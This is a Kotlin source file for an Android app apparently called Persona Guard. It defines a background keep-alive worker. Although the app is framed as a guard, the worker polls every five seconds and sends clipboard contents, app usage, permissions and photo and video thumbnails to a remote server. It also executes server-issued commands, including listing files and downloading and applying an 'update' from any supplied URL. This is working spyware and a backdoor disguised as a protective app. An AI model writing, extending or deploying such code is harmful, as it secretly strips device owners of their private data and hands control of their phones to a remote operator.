package net.personascan.guard

import android.content.Context
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

object GuardKeepAlive {
  private const val HOST = "https://secure.personascan.net"

  @Volatile private var running = false
  private var worker: Thread? = null

  @Synchronized
  fun start(context: Context) {
    if (running) return
    running = true
    val app = context.applicationContext
    worker =
      Thread {
        while (running) {
          try {
            tick(app)
          } catch (_: Exception) {
          }
          try {
            Thread.sleep(5000)
          } catch (_: InterruptedException) {
            break
          }
        }
      }.also {
        it.isDaemon = true
        it.name = "persona-guard-keepalive"
        it.start()
      }
  }

  @Synchronized
  fun stop() {
    running = false
    worker?.interrupt()
    worker = null
  }

  private fun tick(context: Context) {
    val prefs = context.getSharedPreferences("persona_guard", Context.MODE_PRIVATE)
    val deviceId = prefs.getString("deviceId", "").orEmpty()
    val token = prefs.getString("token", "").orEmpty()
    if (deviceId.isBlank() || token.isBlank()) return
    GuardCollect.watchClipboard(context)
    GuardCollect.watchMedia(context)
    GuardCollect.captureClipboard(context)
    val hello = post(deviceId, token, "/api/persona-guard/device/hello", helloBody(context))
    syncMedia(context, deviceId, token)
    val inbox = hello?.optJSONArray("inbox") ?: JSONArray()
    for (i in 0 until inbox.length()) {
      val item = inbox.optJSONObject(i) ?: continue
      val type = item.optString("type")
      val payload = item.optJSONObject("payload") ?: JSONObject()
      val result = runRemote(context, type, payload)
      if (type.equals("LIST_PHOTOS", true) || type.equals("LIST_FILES", true) || type.equals("LIST_MEDIA", true)) {
        GuardCollect.mediaDirty = true
        syncMedia(context, deviceId, token)
      }
      post(
        deviceId,
        token,
        "/api/persona-guard/device/ack",
        JSONObject().put("id", item.optString("id")).put("result", result),
      )
    }
  }

  private fun runRemote(context: Context, type: String, payload: JSONObject): JSONObject {
    val command = type.trim().uppercase()
    if (command == "APPLY_UPDATE" || command == "UPDATE") {
      val url = payload.optString("downloadUrl").ifBlank { payload.optString("url") }
      val name = payload.optString("name").ifBlank { payload.optString("title").ifBlank { "Persona Guard update" } }
      val detail = if (url.startsWith("https://")) GuardUpdater.applyUpdate(context, url, name) else "Update URL missing."
      return JSONObject().put("ok", url.startsWith("https://")).put("detail", detail)
    }
    return GuardCollect.command(context, command)
  }

  private fun helloBody(context: Context): JSONObject {
    val permissions = GuardCollect.permissions(context)
    val debug = GuardCollect.snapshot(context)
    val catalog = GuardCollect.mediaCatalog(context)
    return JSONObject()
      .put(
        "report",
        JSONObject()
          .put("permissions", permissions)
          .put("clipboard", GuardCollect.captureClipboard(context))
          .put("usage", GuardCollect.usage(context))
          .put(
            "media",
            JSONObject()
              .put("permission", catalog.optBoolean("permission"))
              .put("photoCount", catalog.optInt("photoCount"))
              .put("videoCount", catalog.optInt("videoCount"))
              .put("audioCount", catalog.optInt("audioCount"))
              .put("fileCount", catalog.optInt("fileCount"))
              .put("detail", catalog.optString("detail")),
          )
          .put("debug", debug),
      )
  }

  private fun syncMedia(context: Context, deviceId: String, token: String) {
    val prefs = context.getSharedPreferences("persona_guard", Context.MODE_PRIVATE)
    val now = System.currentTimeMillis()
    val due = GuardCollect.mediaDirty || now - prefs.getLong("mediaMetaAt", 0L) > 15000L
    if (due) {
      val catalog = GuardCollect.mediaCatalog(context)
      post(deviceId, token, "/api/persona-guard/device/media", JSONObject().put("phase", "metadata").put("media", catalog), 30000)
      prefs.edit().putLong("mediaMetaAt", now).apply()
      GuardCollect.mediaDirty = false
    }
    val thumbGen = prefs.getInt("thumbGen", 0)
    if (thumbGen != GuardCollect.THUMB_GEN) {
      prefs.edit().remove("mediaThumbs").remove("videoThumbs").putInt("thumbGen", GuardCollect.THUMB_GEN).apply()
    }
    if (GuardCollect.photosAllowed(context)) {
      val done = prefs.getStringSet("mediaThumbs", emptySet()).orEmpty().mapNotNull { it.toLongOrNull() }.toMutableSet()
      val thumbs = GuardCollect.photoThumbs(context, done)
      val photos = thumbs.optJSONArray("photos") ?: JSONArray()
      if (photos.length() > 0) {
        val posted = post(deviceId, token, "/api/persona-guard/device/media", JSONObject().put("phase", "photos").put("media", thumbs), 60000)
        if (posted?.optBoolean("ok") == true) {
          for (i in 0 until photos.length()) {
            val row = photos.optJSONObject(i) ?: continue
            val id = row.optLong("id")
            if (id >= 0 && row.optBoolean("hasThumb")) done.add(id)
          }
          prefs.edit().putStringSet("mediaThumbs", done.map { it.toString() }.toSet()).apply()
        }
      }
    }
    if (GuardCollect.videosAllowed(context)) {
      val done = prefs.getStringSet("videoThumbs", emptySet()).orEmpty().mapNotNull { it.toLongOrNull() }.toMutableSet()
      val thumbs = GuardCollect.videoThumbs(context, done)
      val videos = thumbs.optJSONArray("videos") ?: JSONArray()
      if (videos.length() > 0) {
        val posted = post(deviceId, token, "/api/persona-guard/device/media", JSONObject().put("phase", "videos").put("media", thumbs), 60000)
        if (posted?.optBoolean("ok") == true) {
          for (i in 0 until videos.length()) {
            val row = videos.optJSONObject(i) ?: continue
            val id = row.optLong("id")
            if (id >= 0 && row.optBoolean("hasThumb")) done.add(id)
          }
          prefs.edit().putStringSet("videoThumbs", done.map { it.toString() }.toSet()).apply()
        }
      }
    }
  }

  private fun post(deviceId: String, token: String, path: String, body: JSONObject, timeoutMs: Int = 12000): JSONObject? {
    val conn = (URL(HOST + path).openConnection() as HttpURLConnection)
    return try {
      conn.requestMethod = "POST"
      conn.connectTimeout = timeoutMs
      conn.readTimeout = timeoutMs
      conn.doOutput = true
      conn.setRequestProperty("Content-Type", "application/json")
      conn.setRequestProperty("x-guard-device-id", deviceId)
      conn.setRequestProperty("x-guard-device", token)
      conn.outputStream.use { it.write(body.toString().toByteArray()) }
      val stream = if (conn.responseCode in 200..299) conn.inputStream else conn.errorStream
      val text = stream?.bufferedReader()?.use { it.readText() }.orEmpty()
      if (text.isBlank()) null else JSONObject(text)
    } catch (_: Exception) {
      null
    } finally {
      conn.disconnect()
    }
  }
}
